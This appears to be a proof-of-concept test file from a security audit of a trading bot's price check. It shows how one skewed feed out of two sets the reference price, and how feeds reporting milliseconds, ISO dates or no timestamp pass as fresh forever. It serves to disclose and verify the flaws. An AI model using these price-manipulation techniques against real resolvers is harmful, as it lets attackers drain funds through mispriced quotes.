// PoC 3 (Medium). The HTTP price check (bot.mjs prices()) has two holes inside its own tolerances.
// (a) With an even number of sources the "median" is the upper middle value (ok[n/2]). With the
//     usual two sources, one source that reads high (within maxFeedDisagreementBps, default 1 %)
//     alone sets the reference: the resolver's BUY-ROOT price (side "sell") rises by up to 1 %,
//     more than a 0.5 % spread, so it pays above the honest market for every ROOT it buys.
// (b) Freshness is checked only for a numeric timestamp in SECONDS: a feed that reports milliseconds
//     (the usual JSON convention), an ISO date or no time at all is "fresh" forever, so two feeds
//     frozen hours ago (one upstream outage) still price firm quotes.
// Asserts the attack SUCCEEDS on r10.
import { test } from "node:test";
import assert from "node:assert/strict";
import { setup, newSecret, iceAddress, ROOT, NATIVE } from "./lib/env.mjs";
import { feed } from "./lib/feeds.mjs";

const HONEST = 100n * 10n ** 12n; // wei per ROOT
const market = (urls, extra = {}) => ({
  token: NATIVE, symbol: "ETH", decimals: 18, gasReserve: (10n ** 17n).toString(),
  pricing: { source: "http", urls, spreadBps: 50, ...extra }, limits: { minRoot: (10n * ROOT).toString(), maxRoot: (50_000n * ROOT).toString() },
});

async function sellQuote(env, seedByte) {
  const userIce = await iceAddress(seedByte.repeat(32));
  env.ice.setBalance(userIce, 2_000n * ROOT);
  const r = await env.request({ side: "sell", rootAmount: 1_000n * ROOT, userIce, userEvm: env.evm.accounts[3], hashLock: newSecret().hashLock });
  return env.waitQuote(r.request.id, 5000);
}

test("(a) one high source of two sets the reference: the resolver buys ROOT above the market", async () => {
  const now = () => Math.floor(Date.now() / 1000);
  const honest = await feed(() => ({ pricePerRoot: HONEST.toString(), timestamp: now() }));
  const high = await feed(() => ({ pricePerRoot: ((HONEST * 10_099n) / 10_000n).toString(), timestamp: now() })); // +0.99 %
  const env = await setup({ config: { markets: [market([honest.url, high.url])] } });
  try {
    const q = await sellQuote(env, "51");
    assert.ok(q, "quoted");
    const fair = (1_000n * ROOT * HONEST) / ROOT; // what 1 000 ROOT are worth at the honest price
    const paid = BigInt(q.tokenAmount);
    console.log(`resolver pays ${paid} wei for 1 000 ROOT worth ${fair} at the honest price (${Number(((paid - fair) * 1_000_000n) / fair) / 100} bps above, spread 50 bps)`);
    assert.ok(paid > fair, "the resolver quotes above the honest reference: its spread is gone");
  } finally {
    await env.close();
    honest.close();
    high.close();
  }
});

test("(b) feeds frozen for hours still price quotes when they report ms, ISO dates or no time", async () => {
  const hourAgo = Date.now() - 3600_000;
  const used = [];
  for (const [name, ts] of [["milliseconds", hourAgo], ["ISO date", new Date(hourAgo).toISOString()], ["no time", undefined]]) {
    const body = { pricePerRoot: HONEST.toString(), ...(ts === undefined ? {} : { timestamp: ts }) };
    const a = await feed(body);
    const b = await feed(body);
    const env = await setup({ config: { markets: [market([a.url, b.url], { maxFeedAgeSeconds: 60 })] } });
    try {
      const q = await sellQuote(env, name === "no time" ? "52" : name === "ISO date" ? "53" : "54");
      console.log(`${name}: a feed one hour old ${q ? "IS" : "is not"} used for a firm quote`);
      if (q) used.push(name);
    } finally {
      await env.close();
      a.close();
      b.close();
    }
  }
  assert.deepEqual(used, ["milliseconds", "ISO date", "no time"], "stale feeds priced firm quotes");
});

test("control: fresh feeds (seconds or milliseconds) still price quotes", async () => {
  for (const unit of [1, 1000]) {
    const body = () => ({ pricePerRoot: HONEST.toString(), timestamp: unit === 1 ? Math.floor(Date.now() / 1000) : Date.now() });
    const a = await feed(body);
    const b = await feed(body);
    const env = await setup({ config: { markets: [market([a.url, b.url], { maxFeedAgeSeconds: 60 })] } });
    try {
      assert.ok(await sellQuote(env, unit === 1 ? "55" : "56"), "quoted");
    } finally {
      await env.close();
      a.close();
      b.close();
    }
  }
});
